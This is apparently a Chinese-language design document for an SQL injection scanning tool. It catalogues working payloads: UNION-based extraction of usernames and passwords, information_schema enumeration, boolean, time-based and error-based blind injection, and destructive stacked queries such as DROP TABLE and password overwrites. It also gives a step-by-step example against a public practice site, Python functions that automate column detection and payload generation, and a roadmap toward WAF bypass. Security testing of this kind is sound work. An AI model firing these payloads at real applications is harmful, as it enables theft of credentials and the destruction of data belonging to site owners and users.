# 🎯 SQL注入Payload库

## 当前检测工具包含的Payload

### 数字型注入（Integer-based）

```python
# 基本测试
1 OR 1=1                                    # 返回所有记录
1 AND 1=1                                   # 逻辑测试
1 OR 1=1--                                  # 带注释

# UNION注入
-1 UNION SELECT 1,2,3                       # 基本UNION（3列）
-1 UNION SELECT 1,database(),version()      # 显示数据库信息
-1 UNION SELECT 1,'SQL_INJECTED',user()     # 明显标记
```

### 字符型注入（String-based）

```python
# 基本测试
' OR '1'='1                                 # 单引号
" OR "1"="1                                 # 双引号
' OR 1=1--                                  # 带注释

# UNION注入
' UNION SELECT 1,2,3--                      # 基本UNION（3列）
' UNION SELECT 1,database(),version()--     # 显示数据库信息
' UNION SELECT 1,'SQL_INJECTED',user()--    # 明显标记
```

---

## 🚀 建议添加的高级Payload

### 1. 列数探测（自动化）

```python
# ORDER BY 方法
1 ORDER BY 1--
1 ORDER BY 2--
1 ORDER BY 3--
1 ORDER BY 4--  # 直到报错

# UNION SELECT 方法
-1 UNION SELECT NULL
-1 UNION SELECT NULL,NULL
-1 UNION SELECT NULL,NULL,NULL
-1 UNION SELECT NULL,NULL,NULL,NULL  # 直到成功
```

### 2. 数据库信息收集

```python
# MySQL
-1 UNION SELECT 1,@@version,database()
-1 UNION SELECT 1,user(),@@hostname
-1 UNION SELECT 1,@@datadir,@@basedir

# 表名枚举
-1 UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()

# 列名枚举
-1 UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'

# 数据提取
-1 UNION SELECT 1,username,password FROM users
```

### 3. 明显标记Payload（用于演示）

```python
# 自定义文本
-1 UNION SELECT 1,'HACKED_BY_SCANNER','SQL_INJECTION_SUCCESS'
-1 UNION SELECT 1,'<h1>SQL INJECTED</h1>','Vulnerability Confirmed'

# 数学运算
-1 UNION SELECT 1,1+1,2*3  # 显示 2 和 6

# 时间戳
-1 UNION SELECT 1,NOW(),CURRENT_USER()
```

### 4. 盲注Payload（Boolean-based）

```python
# 布尔盲注
1 AND 1=1  # True
1 AND 1=2  # False

# 条件判断
1 AND (SELECT COUNT(*) FROM users)>0
1 AND LENGTH(database())>5
1 AND SUBSTRING(database(),1,1)='a'
```

### 5. 时间盲注（Time-based）

```python
# MySQL
1 AND SLEEP(5)
1 AND IF(1=1,SLEEP(5),0)

# PostgreSQL
1 AND pg_sleep(5)

# SQL Server
1 WAITFOR DELAY '00:00:05'
```

### 6. 报错注入（Error-based）

```python
# MySQL
1 AND extractvalue(1,concat(0x7e,database()))
1 AND updatexml(1,concat(0x7e,version()),1)

# 双查询
1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(database(),0x3a,FLOOR(RAND()*2))x FROM information_schema.tables GROUP BY x)y)
```

### 7. 堆叠查询（Stacked Queries）

```python
# 多语句执行
1; DROP TABLE users--
1; INSERT INTO users VALUES('hacker','password')--
1; UPDATE users SET password='hacked' WHERE id=1--
```

---

## 📊 Payload优先级

### 高优先级（已实现）✅
- [x] 基本布尔测试（OR 1=1）
- [x] 基本UNION注入（1,2,3）
- [x] 数据库信息（database(), version()）
- [x] 明显标记（'SQL_INJECTED'）

### 中优先级（建议添加）
- [ ] 自动列数探测（ORDER BY / UNION NULL）
- [ ] 表名枚举（information_schema）
- [ ] 列名枚举（information_schema）
- [ ] 数据提取（SELECT username,password）

### 低优先级（高级功能）
- [ ] 盲注检测（Boolean-based）
- [ ] 时间盲注（Time-based）
- [ ] 报错注入（Error-based）
- [ ] 堆叠查询（Stacked Queries）

---

## 🎯 实际应用示例

### 示例1: testphp.vulnweb.com

**目标**: `http://testphp.vulnweb.com/artists.php?artist=1`

**检测流程**:
```python
# 1. 判断注入类型
artist=1'  # SQL错误 → 数字型注入

# 2. 基本测试
artist=1 OR 1=1  # 成功 → 存在注入

# 3. 列数探测
artist=-1 UNION SELECT 1,2,3  # 成功 → 3列

# 4. 数据提取
artist=-1 UNION SELECT 1,database(),version()
# 结果: acuart, 5.7.33

# 5. 明显演示
artist=-1 UNION SELECT 1,'SQL_INJECTED','HACKED'
# 页面显示: SQL_INJECTED / HACKED
```

### 示例2: 字符型注入

**目标**: `http://example.com/search.php?name=admin`

**检测流程**:
```python
# 1. 判断注入类型
name=admin'  # 正常 → 可能是字符型

# 2. 基本测试
name=' OR '1'='1  # 成功 → 存在注入

# 3. 列数探测
name=' UNION SELECT NULL,NULL--  # 成功 → 2列

# 4. 数据提取
name=' UNION SELECT username,password FROM users--
```

---

## 🔧 自动化检测建议

### 1. 智能列数探测

```python
def detect_columns(url, param):
    """自动探测列数"""
    for i in range(1, 10):
        # 方法1: ORDER BY
        payload = f"{param}=1 ORDER BY {i}--"
        if has_error(url + payload):
            return i - 1
        
        # 方法2: UNION SELECT
        cols = ','.join(['NULL'] * i)
        payload = f"{param}=-1 UNION SELECT {cols}"
        if not has_error(url + payload):
            return i
    
    return None
```

### 2. 自适应Payload生成

```python
def generate_payloads(injection_type, columns):
    """根据注入类型和列数生成payload"""
    if injection_type == 'integer':
        base = "1 OR 1=1"
        union = f"-1 UNION SELECT {','.join(['1'] + ['NULL']*(columns-1))}"
    else:
        base = "' OR '1'='1"
        union = f"' UNION SELECT {','.join(['NULL']*columns)}--"
    
    return [base, union]
```

### 3. 响应分析

```python
def analyze_response(response):
    """分析响应判断注入是否成功"""
    # 检查SQL错误
    if 'SQL syntax' in response:
        return 'error'
    
    # 检查明显标记
    if 'SQL_INJECTED' in response:
        return 'confirmed'
    
    # 检查响应长度变化
    if len(response) > baseline_length * 1.5:
        return 'possible'
    
    return 'negative'
```

---

## 📝 当前实现状态

### ✅ 已实现
- 数字型/字符型自动判断
- 基本布尔测试（OR 1=1）
- UNION注入（固定3列）
- 数据库信息提取
- 明显标记payload

### ⚠️ 部分实现
- 列数探测（手动，未自动化）
- 表名/列名枚举（payload存在，未集成）

### ❌ 未实现
- 自动列数探测
- 盲注检测
- 时间盲注
- 报错注入
- 堆叠查询

---

## 🚀 改进建议

### 短期改进（1-2天）
1. **添加自动列数探测**
   - 使用ORDER BY方法
   - 从1到10逐步测试
   - 记录成功的列数

2. **改进UNION payload**
   - 根据探测到的列数动态生成
   - 不再固定使用3列

3. **添加更多明显标记**
   - 数学运算（1+1=2）
   - 时间戳（NOW()）
   - 自定义HTML标签

### 中期改进（1周）
1. **添加表名/列名枚举**
   - 自动查询information_schema
   - 提取所有表名和列名
   - 生成数据提取payload

2. **添加盲注检测**
   - Boolean-based盲注
   - 响应长度对比
   - 内容差异分析

### 长期改进（1个月）
1. **添加时间盲注**
   - SLEEP()函数测试
   - 响应时间分析
   - 自适应延迟调整

2. **添加报错注入**
   - extractvalue()
   - updatexml()
   - 双查询注入

3. **添加WAF绕过**
   - 编码变换
   - 注释插入
   - 大小写混淆

---

## 📚 参考资源

### Payload库
- [PayloadsAllTheThings - SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [SQLMap Tamper Scripts](https://github.com/sqlmapproject/sqlmap/tree/master/tamper)
- [PentestMonkey SQL Injection Cheat Sheet](http://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet)

### 测试靶场
- [testphp.vulnweb.com](http://testphp.vulnweb.com) - Acunetix测试站
- [DVWA](http://www.dvwa.co.uk/) - Damn Vulnerable Web Application
- [SQLi-Labs](https://github.com/Audi-1/sqli-labs) - SQL注入练习平台

---

**最后更新**: 2026-01-17
**版本**: v2.0
**状态**: ✅ 基础功能完整，建议添加高级功能
